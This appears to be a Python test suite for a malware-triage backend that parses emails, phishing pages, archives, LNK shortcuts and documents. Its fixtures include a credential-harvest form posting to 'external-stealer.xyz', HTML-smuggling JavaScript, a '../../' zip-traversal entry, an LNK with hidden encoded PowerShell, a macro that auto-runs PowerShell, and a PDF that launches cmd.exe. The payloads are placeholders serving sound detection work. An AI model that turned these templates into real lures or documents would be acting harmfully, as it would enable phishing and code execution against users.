"""Unit and integration test suite for Phase 19 (Milestone v1.8 / Master Phase 12).

Validates:
1. Email Threat Parser (.eml, .msg, SPF/DKIM/DMARC, hops, attachments, URLs, T1566.001, T1566.002)
2. Advanced Phishing, Quishing & HTML Smuggling (redirects, forms, favicon mmh3, base64 blob carving, T1027.006)
3. Password-Protected Archive & Container Harness (.zip, .7z, brute-force dict, MOTW bypass T1553.005)
4. LNK Shortcut Forensic Parser (MS-SHLLINK binary, arguments, machine NetBIOS ID, icon spoofing, T1059.001)
5. Document Exploit Triager (Office macros, auto-exec, RTF CVE-2017-11882, PDF /Launch /JavaScript)
6. Preflight Triage & Secondary Payload Integration
7. API REST Endpoints (/api/v1/analysis/*)
"""

from __future__ import annotations

import base64
import io
import struct
import subprocess
import tempfile
import zipfile
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from backend.app.analysis.archive_extractor import ArchiveExtractor, detect_archive_type
from backend.app.analysis.document_triager import triage_document
from backend.app.analysis.email_parser import parse_email_bytes
from backend.app.analysis.lnk_parser import parse_lnk_bytes
from backend.app.analysis.ole_parser import OLECompoundFile
from backend.app.analysis.phishing import compute_favicon_hashes, murmurhash3_32, scan_landing_page
from backend.app.analysis.triage import PreflightTriageEngine
from backend.app.main import app

client = TestClient(app)


# ==============================================================================
# 1. EMAIL FORENSIC PARSER TESTS
# ==============================================================================


def test_email_parser_eml_full_forensics():
    """Verify parsing of RFC 822 email with visual headers, auth results, hops, and defanged attachment."""
    eml_content = b"""From: Billing Dept <spoofed@financial-bank.com>
To: target@victim-corp.com
Cc: auditor@victim-corp.com
Subject: Urgent: Wire Transfer Confirmation
Date: Fri, 14 Nov 2026 10:15:30 +0000
Message-ID: <msg-9923812@financial-bank.com>
Return-Path: <bounce@attacker-relay.net>
Reply-To: <collector@attacker-relay.net>
Authentication-Results: mx.victim-corp.com; spf=fail (sender IP 198.51.100.44); dkim=fail; dmarc=fail
Received: from attacker-relay.net ([198.51.100.44]) by relay.isp.net with ESMTP; Fri, 14 Nov 2026 10:15:31 +0000
Received: from relay.isp.net by mx.victim-corp.com with ESMTP; Fri, 14 Nov 2026 10:15:35 +0000
Content-Type: multipart/mixed; boundary="boundary_test_99"

--boundary_test_99
Content-Type: text/html; charset="utf-8"

<p>Please review your invoice: <a href="https://evil-phish.biz/login?user=target">Bank Login</a></p>

--boundary_test_99
Content-Type: application/x-msdownload; name="invoice_details.exe"
Content-Disposition: attachment; filename="invoice_details.exe"

MZ_TEST_PAYLOAD_BIN_DATA
--boundary_test_99--
"""

    res = parse_email_bytes(eml_content, filename="urgent_invoice.eml")

    assert res.subject == "Urgent: Wire Transfer Confirmation"
    assert "spoofed@financial-bank.com" in res.from_address
    assert "target@victim-corp.com" in res.to_addresses[0]
    assert "auditor@victim-corp.com" in res.cc_addresses[0]
    assert res.auth_results["spf"] == "fail"
    assert res.auth_results["dkim"] == "fail"
    assert res.auth_results["dmarc"] == "fail"

    # Hops
    assert len(res.hop_graph) == 2
    assert res.hop_graph[0]["from_host"] == "relay.isp.net"
    assert res.hop_graph[1]["from_host"] == "attacker-relay.net"
    assert res.hop_graph[1]["src_ip"] == "198.51.100.44"

    # Attachments
    assert len(res.attachments) == 1
    att = res.attachments[0]
    assert att["filename"] == "invoice_details.exe"
    assert att["defanged_name"] == "invoice_details.exe.malware"
    assert att["is_executable"] is True
    assert att["is_suspicious"] is True
    assert len(att["sha256"]) == 64

    # URLs
    assert "https://evil-phish.biz/login?user=target" in res.extracted_urls

    # Threat Scoring & ATT&CK
    assert res.risk == "malicious"
    assert res.score >= 80
    assert "T1566.001" in res.mitre_techniques
    assert "T1566.002" in res.mitre_techniques
    assert "Email.ExecutableAttachment" in res.threat_tags
    assert "Email.SPFFail" in res.threat_tags


# ==============================================================================
# 2. PHISHING, QUISHING & HTML SMUGGLING TESTS
# ==============================================================================


def test_murmurhash3_32_and_favicon():
    """Verify standard signed 32-bit MurmurHash3 calculation matching Shodan."""
    assert murmurhash3_32(b"") == 0
    assert murmurhash3_32(b"test") == -1167338989

    fav_data = b"FAVICON_DATA_BYTES_123"
    fav_res = compute_favicon_hashes(fav_data)
    assert "md5" in fav_res
    assert "murmur3" in fav_res
    assert fav_res["size_bytes"] == len(fav_data)


def test_html_smuggling_and_credential_harvest():
    """Verify detection of JavaScript HTML smuggling, decoded payload extraction, and password harvest form."""
    dummy_exe = b"MZ" + b"\x90" * 80 + b"THIS_IS_A_SMUGGLED_BINARY"
    b64_str = base64.b64encode(dummy_exe).decode()

    html = f"""
    <!DOCTYPE html>
    <html>
    <head><title>Microsoft 365 Verification Portal</title></head>
    <body>
      <form action="https://external-stealer.xyz/harvest" method="POST">
        <input type="text" name="email" value="analyst@corp.com">
        <input type="password" name="passwd">
        <button type="submit">Sign In</button>
      </form>
      <script>
        var binaryB64 = "{b64_str}";
        var blob = new Blob([binaryB64], {{type: 'application/octet-stream'}});
        var url = window.URL.createObjectURL(blob);
        var a = document.createElement('a');
        a.href = url;
        a.download = 'payload.exe';
        a.click();
      </script>
    </body>
    </html>
    """

    res = scan_landing_page(html, target_url="http://fake-office-login.site")

    assert res.is_phishing is True
    assert res.has_password_input is True
    assert res.has_external_form is True
    assert res.has_html_smuggling is True
    assert len(res.smuggled_payloads) >= 1

    smuggled = res.smuggled_payloads[0]
    assert smuggled["is_executable"] is True
    assert smuggled["suggested_name"] == "smuggled_script_payload.exe.malware"
    assert len(smuggled["sha256"]) == 64

    assert "T1027.006" in res.mitre_techniques
    assert "T1566.002" in res.mitre_techniques
    assert "T1056.003" in res.mitre_techniques
    assert "Phishing.HTMLSmuggling" in res.threat_tags
    assert "Phishing.CredentialHarvest" in res.threat_tags


# ==============================================================================
# 3. PASSWORD ARCHIVE & CONTAINER TESTS
# ==============================================================================


def test_archive_extractor_plain_zip_and_traversal():
    """Verify unpacking of standard zip with defanging and traversal prevention."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("benign.txt", b"plain text")
        zf.writestr("../../evil_startup.bat", b"@echo off\nevil.exe")
        zf.writestr("subfolder/loader.scr", b"MZ_LOADER_BYTES")

    res = ArchiveExtractor.unpack(buf.getvalue(), filename="test_traversal.zip")

    assert res.status == "success"
    assert res.archive_type == "zip"
    assert res.is_encrypted is False
    assert len(res.files) == 3

    # Check that traversal path was sanitized
    file_rel_paths = [f["rel_path"] for f in res.files]
    assert not any(".." in p for p in file_rel_paths)

    # Check defanging
    exec_files = [f for f in res.files if f["is_executable"]]
    assert len(exec_files) == 2
    assert all(f["defanged_name"].endswith(".malware") for f in exec_files)
    assert "Archive.ContainsExecutable" in res.threat_tags
    assert "T1204.002" in res.mitre_techniques


def test_archive_extractor_password_bruteforce():
    """Verify dictionary brute-forcing against common malware passwords using 7z."""
    with tempfile.TemporaryDirectory() as td:
        src = Path(td) / "secret_implant.ps1"
        src.write_text("Write-Host 'Active Implant'")
        arch_path = Path(td) / "password_protected.7z"

        # Create password-protected 7z with 'infected'
        subprocess.run(
            ["/usr/bin/7z", "a", "-pinfected", str(arch_path), str(src)],
            stdout=subprocess.DEVNULL,
            check=True,
        )

        res = ArchiveExtractor.unpack(arch_path.read_bytes(), filename="password_protected.7z")

        assert res.status == "success"
        assert res.is_encrypted is True
        assert res.unlocked_with_password == "infected"
        assert len(res.files) == 1
        assert res.files[0]["is_executable"] is True
        assert res.files[0]["defanged_name"] == "secret_implant.ps1.malware"
        assert "Archive.PasswordProtected" in res.threat_tags


def test_container_motw_bypass_tagging():
    """Verify container (.iso / .vhd) triggers MOTW evasion technique T1553.005."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("payload.exe", b"MZ_TEST_PAYLOAD")

    # Name file as .iso to simulate disk container
    res = ArchiveExtractor.unpack(buf.getvalue(), filename="delivery_container.iso")

    assert res.status == "success"
    assert "Container.MOTWEvasion" in res.threat_tags
    assert "T1553.005" in res.mitre_techniques


# ==============================================================================
# 4. LNK SHORTCUT PARSER TESTS
# ==============================================================================


def test_lnk_parser_lolbin_and_whitespace():
    """Verify pure-Python MS-SHLLINK parser extracting flags, Tracker NetBIOS ID, and whitespace padding."""
    header = bytearray(76)
    struct.pack_into("<I", header, 0, 76)
    header[4:20] = b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
    # flags: HasArguments (0x20) | HasIconLocation (0x40) | IsUnicode (0x80)
    struct.pack_into("<I", header, 20, 0x20 | 0x40 | 0x80)
    struct.pack_into("<I", header, 60, 7)  # SW_SHOWMINNOACTIVE (7)

    # Arguments with excessive whitespace padding before payload
    padding = " " * 60
    args_str = f"powershell.exe -w hidden -enc{padding}VABlAHMAdA=="
    args_data = struct.pack("<H", len(args_str)) + args_str.encode("utf-16le")

    icon_str = "C:\\Windows\\System32\\shell32.dll"
    icon_data = struct.pack("<H", len(icon_str)) + icon_str.encode("utf-16le")

    # TrackerDataBlock
    tracker = bytearray(0x60)
    struct.pack_into("<I", tracker, 0, 0x60)
    struct.pack_into("<I", tracker, 4, 0xA0000003)
    tracker[16:26] = b"VICTIM-PC0"

    terminal = struct.pack("<I", 0)

    lnk_bytes = bytes(header + args_data + icon_data + tracker + terminal)

    res = parse_lnk_bytes(lnk_bytes)

    assert res.is_suspicious is True
    assert res.machine_id == "VICTIM-PC0"
    assert "SW_SHOWMINNOACTIVE" in res.show_command
    assert "powershell" in res.command_line_args
    assert res.icon_location == icon_str
    assert res.score >= 80

    assert "LNK.LOLBin.powershell" in res.threat_tags
    assert "LNK.HiddenWindow" in res.threat_tags
    assert "LNK.WhitespacePadding" in res.threat_tags
    assert "LNK.IconSpoofing" in res.threat_tags
    assert "T1059.001" in res.mitre_techniques
    assert "T1564.001" in res.mitre_techniques
    assert "T1036.005" in res.mitre_techniques


# ==============================================================================
# 5. DOCUMENT EXPLOIT TRIAGER TESTS
# ==============================================================================


def test_document_triager_pdf_triggers():
    """Verify PDF scanner identifies /JavaScript and /Launch triggers."""
    pdf_bytes = b"""%PDF-1.7
1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert("PWN");) >> >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /AA << /O << /S /Launch /F (cmd.exe) /P (/c calc.exe) >> >> >>
endobj
%%EOF"""

    res = triage_document(pdf_bytes, filename="resume.pdf")

    assert res.doc_type == "pdf"
    assert res.risk == "malicious"
    assert res.score >= 70
    assert "/JavaScript" in res.pdf_indicators
    assert "/Launch" in res.pdf_indicators
    assert "/OpenAction" in res.pdf_indicators
    assert "PDF.EmbeddedJavaScript" in res.threat_tags
    assert "PDF.LaunchExecution" in res.threat_tags
    assert "T1059.007" in res.mitre_techniques
    assert "T1204.002" in res.mitre_techniques


def test_document_triager_rtf_cve_2017_11882():
    """Verify RTF triage flags Equation Editor exploit CVE-2017-11882."""
    rtf_bytes = b"{\\rtf1\\ansi\\ansicpg1252 {\\object\\objocx\\objdata 02ce020000000000c00000000000004600000000...}}"

    res = triage_document(rtf_bytes, filename="urgent_order.rtf")

    assert res.doc_type == "rtf"
    assert res.risk == "malicious"
    assert any("CVE-2017-11882" in cve for cve in res.cve_indicators)
    assert "RTF.CVE-2017-11882" in res.threat_tags
    assert "T1204.002" in res.mitre_techniques


def test_document_triager_office_macro_autoexec():
    """Verify Office OpenXML (.docm) macro auto-execution hook detection."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("[Content_Types].xml", b"<Types></Types>")
        zf.writestr(
            "word/vbaProject.bin",
            b'Sub AutoOpen()\nCreateObject("WScript.Shell").Run "powershell.exe -enc AAAA", 0\nEnd Sub',
        )

    res = triage_document(buf.getvalue(), filename="invoice.docm")

    assert res.doc_type == "office_openxml"
    assert res.has_macros is True
    assert "autoopen" in res.auto_exec_hooks
    assert "wscript.shell" in res.suspicious_calls
    assert "powershell" in res.suspicious_calls
    assert "Office.AutoExecHook" in res.threat_tags
    assert "T1059.005" in res.mitre_techniques
    assert "T1204.002" in res.mitre_techniques


# ==============================================================================
# 6. PREFLIGHT TRIAGE INTEGRATION TESTS
# ==============================================================================


def test_preflight_triage_engine_complex_integration():
    """Verify PreflightTriageEngine seamlessly executes Phase 19 triagers."""
    eml = b"""From: boss@corp.com
To: employee@corp.com
Subject: Action Required: Review Q4 Budget
Authentication-Results: spf=fail; dkim=fail; dmarc=fail

Please check: https://fake-portal.com/budget
"""

    report = PreflightTriageEngine.triage_sample(eml, filename="budget_review.eml")

    assert report.architecture == "Email Message (RFC 822 / MIME)"
    assert report.initial_risk == "malicious"
    assert report.email_findings is not None
    assert report.email_findings["subject"] == "Action Required: Review Q4 Budget"
    assert "Email.SPFFail" in report.tags
    assert "T1566.002" in report.tags


# ==============================================================================
# 7. API REST ENDPOINT TESTS
# ==============================================================================


def test_api_analysis_email_endpoint():
    """Test POST /api/v1/analysis/email endpoint."""
    eml = b"""From: support@service.com\nTo: user@victim.com\nSubject: Hello\n\nVisit https://safe.com"""
    resp = client.post("/api/v1/analysis/email", content=eml, headers={"x-filename": "test.eml"})
    assert resp.status_code == 200
    data = resp.json()
    assert data["subject"] == "Hello"
    assert "https://safe.com" in data["extracted_urls"]


def test_api_analysis_phishing_endpoint():
    """Test POST /api/v1/analysis/phishing/scan endpoint."""
    html = """<html><head><title>Login</title></head><body><form action="http://other.com/login" method="POST"><input type="password" name="p"></form></body></html>"""
    resp = client.post("/api/v1/analysis/phishing/scan", json={"html_content": html, "target_url": "http://my.com"})
    assert resp.status_code == 200
    data = resp.json()
    assert data["is_phishing"] is True
    assert data["has_password_input"] is True


def test_api_analysis_archive_endpoint():
    """Test POST /api/v1/analysis/archive/unpack endpoint."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("test.txt", b"hello world")
    resp = client.post(
        "/api/v1/analysis/archive/unpack",
        content=buf.getvalue(),
        headers={"x-filename": "test.zip"},
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["status"] == "success"
    assert data["total_files"] == 1


def test_api_analysis_lnk_endpoint():
    """Test POST /api/v1/analysis/lnk endpoint."""
    header = bytearray(76)
    struct.pack_into("<I", header, 0, 76)
    header[4:20] = b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
    struct.pack_into("<I", header, 20, 0)
    struct.pack_into("<I", header, 60, 1)

    resp = client.post("/api/v1/analysis/lnk", content=bytes(header))
    assert resp.status_code == 200
    data = resp.json()
    assert data["is_suspicious"] is False
    assert "SW_SHOWNORMAL" in data["show_command"]


def test_api_analysis_document_endpoint():
    """Test POST /api/v1/analysis/document endpoint."""
    pdf = b"%PDF-1.4\n1 0 obj << /JavaScript (app.alert(1)) >> endobj\n%%EOF"
    resp = client.post(
        "/api/v1/analysis/document",
        content=pdf,
        headers={"x-filename": "sample.pdf"},
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["doc_type"] == "pdf"
    assert "PDF.EmbeddedJavaScript" in data["threat_tags"]
